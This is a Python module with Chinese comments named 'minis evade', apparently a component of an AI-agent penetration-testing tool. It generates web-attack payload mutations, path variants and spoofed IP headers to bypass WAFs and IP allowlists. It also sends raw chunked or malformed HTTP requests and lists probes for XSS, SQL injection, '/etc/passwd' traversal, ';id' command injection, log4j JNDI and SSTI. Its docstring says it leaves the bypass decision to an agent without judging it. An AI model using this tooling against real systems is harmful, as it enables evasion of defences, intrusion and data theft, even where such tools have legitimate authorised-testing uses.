#!/usr/bin/env python3
"""minis evade — 载荷变异 / 请求形态变异 / WAF 绕过探测。

不判断“该不该绕”，只把可选的变形全部列出来并实测哪一种没被拦，
由上层（Agent）决定用不用。仅用于已获授权的目标。

主要出口：
  mutate(payload)                  -> [(名字, 变形后载荷), ...]
  variant_urls(url, param, value)  -> [(名字, url), ...]
  header_sets()                    -> [(名字, {头}), ...]
  raw_http(...)                    -> 自建 socket 请求（分块 / 畸形头）
"""
import base64
import random
import re
import socket
import ssl
import time
import urllib.parse

# ---------------------------------------------------------------- 载荷变形

def _m_raw(p):
    return p


def _m_url(p):
    return urllib.parse.quote(p, safe="")


def _m_url2(p):
    return urllib.parse.quote(_m_url(p), safe="")


def _m_case(p):
    out = []
    for ch in p:
        out.append(ch.upper() if random.random() < 0.5 else ch.lower())
    return "".join(out)


def _m_entity(p):
    # 只转 < > " ' ( ) 与空格，保留可读性
    table = {"<": "&#x3c;", ">": "&#x3e;", '"': "&quot;", "'": "&#x27;", "(": "&#x28;", ")": "&#x29;"}
    return "".join(table.get(c, c) for c in p)


def _m_entity_dec(p):
    table = {"<": "&#60;", ">": "&#62;", '"': "&#34;", "'": "&#39;"}
    return "".join(table.get(c, c) for c in p)


def _m_sqlcomment(p):
    # UNION SELECT -> UN/**/ION SEL/**/ECT，并处理常见关键字
    for kw in ("UNION", "SELECT", "FROM", "WHERE", "AND", "OR", "SLEEP", "BENCHMARK", "INFORMATION_SCHEMA"):
        p = re.sub(kw, kw[:2] + "/**/" + kw[2:], p, flags=re.I)
    p = re.sub(r"\s+", "/**/", p)
    return p


def _m_space(p):
    return re.sub(r"\s+", "\t", p)


def _m_space_url(p):
    return p.replace(" ", "%20").replace("\t", "%09")


def _m_newline(p):
    return re.sub(r"\s+", "%0a", p)


def _m_plus(p):
    return re.sub(r"\s+", "+", p)


def _m_fullwidth(p):
    return "".join(chr(ord(c) + 0xFEE0) if 0x21 <= ord(c) <= 0x7E else c for c in p)


def _m_nul(p):
    return "%00" + p


def _m_b64(p):
    return base64.b64encode(p.encode()).decode()


def _m_dotdot(p):
    # 路径穿越写法变体
    return p.replace("../", "..%2f").replace("../", "....//")


def _m_overlong(p):
    # UTF-8 overlong 编码的 < 与 /
    return p.replace("<", "%c0%bc").replace("/", "%c0%af")


MUTATORS = [
    ("raw", _m_raw),
    ("url", _m_url),
    ("url2", _m_url2),
    ("case", _m_case),
    ("entity", _m_entity),
    ("entity10", _m_entity_dec),
    ("sqlcomment", _m_sqlcomment),
    ("tab", _m_space),
    ("tab_url", _m_space_url),
    ("newline", _m_newline),
    ("plus", _m_plus),
    ("fullwidth", _m_fullwidth),
    ("nul", _m_nul),
    ("base64", _m_b64),
    ("dotdot", _m_dotdot),
    ("overlong", _m_overlong),
]


def mutate(payload, kinds=None):
    """返回 [(名字, 载荷)]，默认全部；kinds 可指定子集（逗号名列表）。"""
    res = []
    for name, fn in MUTATORS:
        if kinds and name not in kinds:
            continue
        try:
            v = fn(payload)
        except Exception:
            continue
        if v is None:
            continue
        res.append((name, v))
    # 去重但保留首个名字
    seen, uniq = set(), []
    for name, v in res:
        if v in seen:
            continue
        seen.add(v)
        uniq.append((name, v))
    return uniq


# ---------------------------------------------------------------- URL 形态

def set_param(url, param, value):
    """把 url 里 param 的值替换成 value；没有就追加。"""
    u = urllib.parse.urlsplit(url)
    q = urllib.parse.parse_qsl(u.query, keep_blank_values=True)
    hit = False
    nq = []
    for k, v in q:
        if k == param:
            nq.append((k, value))
            hit = True
        else:
            nq.append((k, v))
    if not hit:
        nq.append((param, value))
    return urllib.parse.urlunsplit((u.scheme, u.netloc, u.path, urllib.parse.urlencode(nq), u.fragment))


PATH_VARIANTS = [
    ("plain", lambda p: p),
    ("semicolon", lambda p: p + ";.css"),
    ("dotseg", lambda p: re.sub(r"/([^/]+)$", r"/./\1", p)),
    ("doubleslash", lambda p: p.replace("/", "//", 1)),
    ("encdot", lambda p: p.replace("/", "/%2e/", 1)),
    ("trailingslash", lambda p: p + "/"),
    ("dotjson", lambda p: p + ".json"),
]


def path_variants(path):
    res = []
    for name, fn in PATH_VARIANTS:
        try:
            res.append((name, fn(path)))
        except Exception:
            pass
    return res


def header_sets(ip="127.0.0.1"):
    """常见“内网/本机”伪造头，用于绕 IP 白名单类判断。"""
    return [
        ("xff", {"X-Forwarded-For": ip}),
        ("xreal", {"X-Real-IP": ip}),
        ("clientip", {"X-Client-IP": ip}),
        ("origip", {"X-Originating-IP": ip}),
        ("remoteaddr", {"X-Remote-Addr": ip}),
        ("trueclient", {"True-Client-IP": ip}),
        ("cfconnecting", {"CF-Connecting-IP": ip}),
        ("forwarded", {"Forwarded": "for=%s" % ip}),
        ("xff-chain", {"X-Forwarded-For": "%s, 127.0.0.1, 10.0.0.1" % ip}),
        ("host-local", {"X-Forwarded-Host": "localhost"}),
    ]


METHODS = ["GET", "POST", "PUT", "PATCH", "OPTIONS", "HEAD"]


# ---------------------------------------------------------------- 原始 socket

def raw_http(host, port=80, tls=False, payload=b"", timeout=10.0):
    """直接发原始字节，绕开 urllib 的规范化。返回 (status, head_text, body_bytes)。"""
    s = socket.create_connection((host, port), timeout=timeout)
    try:
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=host)
        s.sendall(payload)
        chunks = []
        while True:
            try:
                b = s.recv(65536)
            except socket.timeout:
                break
            if not b:
                break
            chunks.append(b)
            if sum(len(x) for x in chunks) > 2 * 1024 * 1024:
                break
    finally:
        try:
            s.close()
        except Exception:
            pass
    data = b"".join(chunks)
    head, _, body = data.partition(b"\r\n\r\n")
    m = re.match(rb"HTTP/\d\.\d (\d{3})", head)
    return (int(m.group(1)) if m else 0), head.decode("latin-1", "replace"), body


def raw_request(host, path, method="GET", headers=None, body=b"", version="HTTP/1.1",
                chunked=False, tls=False, port=None, timeout=10.0, header_case=None):
    """构造并发送一个原始请求。chunked=True 时把 body 切块。"""
    hdrs = dict(headers or {})
    hdrs.setdefault("Host", host)
    hdrs.setdefault("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/134.0")
    hdrs.setdefault("Connection", "close")
    if body:
        hdrs.setdefault("Content-Length", str(len(body)))
    if chunked:
        hdrs.pop("Content-Length", None)
        hdrs["Transfer-Encoding"] = "chunked"
    lines = ["%s %s %s" % (method, path, version)]
    for k, v in hdrs.items():
        if header_case == "lower":
            k = k.lower()
        elif header_case == "upper":
            k = k.upper()
        elif header_case == "weird":
            k = "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(k))
        lines.append("%s: %s" % (k, v))
    raw = ("\r\n".join(lines) + "\r\n\r\n").encode()
    if body:
        if chunked:
            for i in range(0, len(body), max(1, len(body) // 3 or 1)):
                part = body[i:i + max(1, len(body) // 3)]
                raw += ("%x\r\n" % len(part)).encode() + part + b"\r\n"
            raw += b"0\r\n\r\n"
        else:
            raw += body
    return raw_http(host, port or (443 if tls else 80), tls, raw, timeout=timeout)


def waf_probe_payloads():
    """常用“看有没有被拦”的探针，返回 [(标签, 载荷)]。"""
    return [
        ("xss", "<script>alert(1)</script>"),
        ("sqli", "' AND 1=1-- -"),
        ("sqli-union", "1 UNION SELECT NULL-- -"),
        ("traversal", "../../../../etc/passwd"),
        ("rce", ";id"),
        ("log4j", "${jndi:ldap://127.0.0.1/a}"),
        ("ssrf", "http://127.0.0.1:80/"),
        ("ssti", "{{7*7}}"),
    ]


def sleep_delay(base=0.0, jitter=0.0):
    if base or jitter:
        time.sleep(max(0.0, base + random.uniform(0, jitter)))
